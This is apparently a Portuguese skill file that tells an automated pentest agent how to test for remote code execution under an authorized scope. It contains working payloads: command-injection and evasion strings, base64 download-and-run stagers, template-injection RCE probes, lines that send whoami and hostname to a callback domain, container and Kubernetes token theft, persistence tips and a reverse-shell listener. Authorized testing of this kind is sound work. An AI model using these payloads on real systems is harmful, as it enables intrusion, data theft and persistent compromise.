---
name: rce
description: Teste de RCE cobrindo injeção de comando, desserialização, injeção de template e avaliação de código
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
  origin: strix-agents/vulnerabilities/rce.md
---

# RCE

> Uso autorizado apenas. Nada aqui se aplica fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo = pare.

## Quando usar
Teste de RCE cobrindo injeção de comando, desserialização, injeção de template e avaliação de código

## Pré-requisitos / escopo
- Engajamento com escopo e autorização válidos (``anubis.guard.scope``); o alvo
  precisa estar in-scope antes de qualquer comando.
- Sandbox Kali ativo; proxy de evidência de pé quando houver tráfego HTTP.
- Perfil de ruído e budget definidos (``quiet``/``balanced``/``aggressive``).

## Procedimento
Execução remota de código leva a controle total do servidor quando o input chega a primitivas de execução: wrappers de comando do SO, avaliadores dinâmicos, template engines, desserializadores, pipelines de mídia e ferramental de build/runtime. Foque em oráculos discretos e portáveis e encadeie até shells estáveis só quando necessário.

### Superfície de ataque

**Execução de comando**
- execução de comando do SO via wrappers (shells, utilitários de sistema, CLIs)

**Avaliação dinâmica**
- template engines, expression languages, eval/vm

**Desserialização**
- desserialização insegura e cadeias de gadgets em várias linguagens

**Pipelines de mídia**
- ImageMagick, Ghostscript, ExifTool, LaTeX, ffmpeg

**Cadeias de SSRF**
- serviços internos expondo primitivas de execução (FastCGI, Redis)

**Escalação em container**
- RCE na app até comprometimento de node/cluster via Docker/Kubernetes

### Canais de detecção

#### Baseado em tempo

**Unix**
- `;sleep 1`, `` `sleep 1` ``, `|| sleep 1`
- Condicione os delays com subcomandos curtos para reduzir ruído

**Windows**
- CMD: `& timeout /t 2 &`, `ping -n 2 127.0.0.1`
- PowerShell: `Start-Sleep -s 2`

#### OAST

Use `interactsh-client -v` no sandbox para cunhar um domínio de callback
único (`*.oast.fun`); substitua `attacker.tld` por ele abaixo. Cada
invocação imprime hits DNS/HTTP de entrada no stdout em tempo real.

**DNS**
```bash
nslookup $(whoami).xyz.oast.fun
```

**HTTP**
```bash
curl https://xyz.oast.fun/$(hostname)
```

#### Baseado em saída

**Direto**
```bash
;id;uname -a;whoami
```

**Codificado**
```bash
;(id;hostname)|base64
```

### Vulnerabilidades-chave

#### Injeção de comando

**Delimitadores e operadores**
- Unix: `; | || & && `cmd` $(cmd) $() ${IFS}` quebra de linha/tab
- Windows: `& | || ^`

**Injeção de argumento**
- Injete flags/nomes de arquivo nos argumentos da CLI (ex.: `--output=/tmp/x`, `--config=`)
- Saia de segmentos entre aspas alternando aspas e escapes
- Expansão de ambiente: `$PATH`, `${HOME}`, command substitution
- Windows: `%TEMP%`, `!VAR!`, PowerShell `$(...)`

**Confusão de path e builtin**
- Force caminhos absolutos (`/usr/bin/id`) em vez de depender do PATH
- Use builtins ou ferramentas alternativas (`printf`, `getent`) quando `id` é filtrado
- Use wrappers `sh -c` ou `cmd /c` para chegar ao shell

**Evasão**
- Whitespace/IFS: `${IFS}`, `$'\t'`, `<`
- Token splitting: `w'h'o'a'm'i`, `w"h"o"a"m"i`
- Montagem por variável: `a=i;b=d; $a$b`
- Stagers base64: `echo payload | base64 -d | sh`
- PowerShell: `IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)))`

#### Injeção de template

Identifique as template engines server-side: Jinja2/Twig/Blade/Freemarker/Velocity/Thymeleaf/EJS/Handlebars/Pug

**Sondas mínimas**
```
Jinja2: {{7*7}} → {{cycler.__init__.__globals__['os'].popen('id').read()}}
Twig: {{7*7}} → {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}
Freemarker: ${7*7} → <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
EJS: <%= global.process.mainModule.require('child_process').execSync('id') %>
```

#### Desserialização e EL

**Java**
- cadeias de gadgets via CommonsCollections/BeanUtils/Spring
- Ferramentas: ysoserial
- cadeias JNDI/LDAP (estilo Log4Shell) quando lookups são alcançáveis

**.NET**
- BinaryFormatter/DataContractSerializer
- APIs aceitando ViewState não confiável sem MAC

**PHP**
- `unserialize()` e metadata de PHAR
- cadeias de gadgets autoloaded em frameworks e plugins

**Python/Ruby**
- pickle, `yaml.load`/`unsafe_load`, Marshal
- auto-desserialização em filas de mensagem/caches

**Expression languages**
- OGNL/SpEL/MVEL/EL alcançando Runtime/ProcessBuilder/exec

#### Pipelines de mídia e documento

**ImageMagick/GraphicsMagick**
- policy.xml pode limitar delegates; teste os vetores legados mesmo assim
```
push graphic-context
fill 'url(https://x.tld/a"|id>/tmp/o")'
pop graphic-context
```

**Ghostscript**
- PostScript em PDFs/PS: operadores de arquivo `%pipe%id`

**ExifTool**
- metadata forjada invocando ferramentas externas ou bugs de biblioteca

**LaTeX**
- `\write18`/`--shell-escape`, piping de `\input`; filtros pandoc

**ffmpeg**
- truques de concat/protocolo mediados por flags de compilação

#### SSRF até RCE

**FastCGI**
- `gopher://` para php-fpm (monte records FPM para invocar system/exec)

**Redis**
- `gopher://` para escrever cron/authorized_keys ou webroot
- Module load quando permitido

**Interfaces admin**
- script console do Jenkins, Spark UI, kernels Jupyter alcançáveis internamente

#### Container e Kubernetes

**Docker**
- A partir da RCE na app, inspecione `/.dockerenv`, `/proc/1/cgroup`
- Enumere mounts e capabilities: `capsh --print`
- Abusos: docker.sock montado, mounts hostPath, containers privilegiados
- Escreva em `/proc/sys/kernel/core_pattern` ou monte o host com `--privileged`

**Kubernetes**
- Roube o token de service account de `/var/run/secrets/kubernetes.io/serviceaccount`
- Consulte a API por pods/secrets; enumere RBAC
- Fale com o kubelet em 10250/10255; faça exec nos pods
- Escale via pods privilegiados, mounts hostPath ou daemonsets

### Técnicas de bypass

**Diferenças de encoding**
- URL encoding, normalização Unicode, inserção de comentário, caixa mista
- request smuggling para alcançar parsers alternativos

**Binários alternativos**
- caminhos absolutos e binários alternativos (busybox, sh, env)
- variações Windows (PowerShell vs CMD)
- bypasses de constrained language

### Pós-exploração

**Escalação de privilégio**
- `sudo -l`; binários SUID; capabilities (`getcap -r / 2>/dev/null`)

**Persistência**
- serviços cron/systemd/user; web shell atrás de auth
- hooks de plugin; supply chain em CI/CD

**Movimento lateral**
- chaves SSH, credenciais de metadata de cloud, tokens de serviço interno

### Metodologia de teste

1. **Identifique os sinks** - wrappers de comando, render de template, desserialização, conversores de arquivo, geradores de relatório, hooks de plugin
2. **Estabeleça o oráculo** - timing, callbacks DNS/HTTP ou diffs determinísticos de saída (length/ETag)
3. **Confirme o contexto** - usuário, diretório de trabalho, PATH, shell, SELinux/AppArmor, containerização
4. **Mapeie as fronteiras** - locais de leitura/escrita, egress de saída
5. **Avance até o controle** - file write, execução agendada, hooks de restart de serviço

### Validação

1. Entregue um oráculo mínimo e confiável (DNS/HTTP/timing) provando execução de código
2. Mostre o contexto do comando (uid, gid, cwd, env) e a saída controlada
3. Demonstre persistência ou file write sob as restrições da aplicação
4. Se estiver em container, prove tentativas de travessia de fronteira (arquivos do host, APIs kube) e se elas funcionam
5. Mantenha as PoCs mínimas e reproduzíveis entre execuções e transportes

### Falsos positivos

- Apenas crashes ou timeouts sem comportamento controlado
- execução filtrada de um subconjunto limitado de comandos sem args controlados pelo atacante
- interpretadores em sandbox rodando numa VM restrita sem IO ou spawn de processo
- saídas simuladas não derivadas de comandos executados

### Impacto

- Controle remoto do sistema sob o usuário da aplicação; escalação potencial a root
- roubo de dados, comprometimento de chave de criptografia/assinatura, inserção em supply chain, movimento lateral
- comprometimento de cluster quando combinado com configurações erradas de container/Kubernetes

### Dicas de operador

1. Prefira oráculos OAST; evite sleeps longos — delays curtos e condicionados reduzem ruído
2. Quando a injeção de comando é fraca, pivote para file write ou caminhos de desserialização/SSTI
3. Trate conversores/renderers como sinks de primeira classe; muitos rodam fora do processo com delegates poderosos
4. Para Java/.NET, enumere classpaths/assemblies e gadgets conhecidos; verifique com payloads out-of-band
5. Confirme o ambiente: PATH, shell, umask, SELinux/AppArmor, caps do container
6. Mantenha payloads portáveis (POSIX/BusyBox/PowerShell) e minimize dependências
7. Documente a menor cadeia de exploit que prova impacto durável; evite drops de shell desnecessários

### Ferramental

- Listener de reverse shell: `ncat -lvnp 4444` (no sandbox; `ncat` é a
  variante de netcat que vem na imagem). Combine com um payload de shell
  one-shot só quando OAST + leituras seletivas forem insuficientes — nunca
  deixe um shell persistente quando um único comando direcionado prova o
  ponto.

### Resumo

RCE é uma propriedade da fronteira de execução. Ache o sink, estabeleça um oráculo discreto e escale até controle durável só até onde for necessário. Valide entre transportes e ambientes; as defesas costumam diferir por caminho de código.

## Evidência a capturar
- Requisição e resposta HTTP verbatim (par request/response do proxy),
- PoC mínimo executável e os passos exatos de reprodução,
- Resultado observado que prova o impacto (dado vazado, execução, bypass).

## Saída esperada
Findings verificados (status ``verified``/``reproducible``) com severidade, CVSS, classificação OWASP e evidência vinculada.
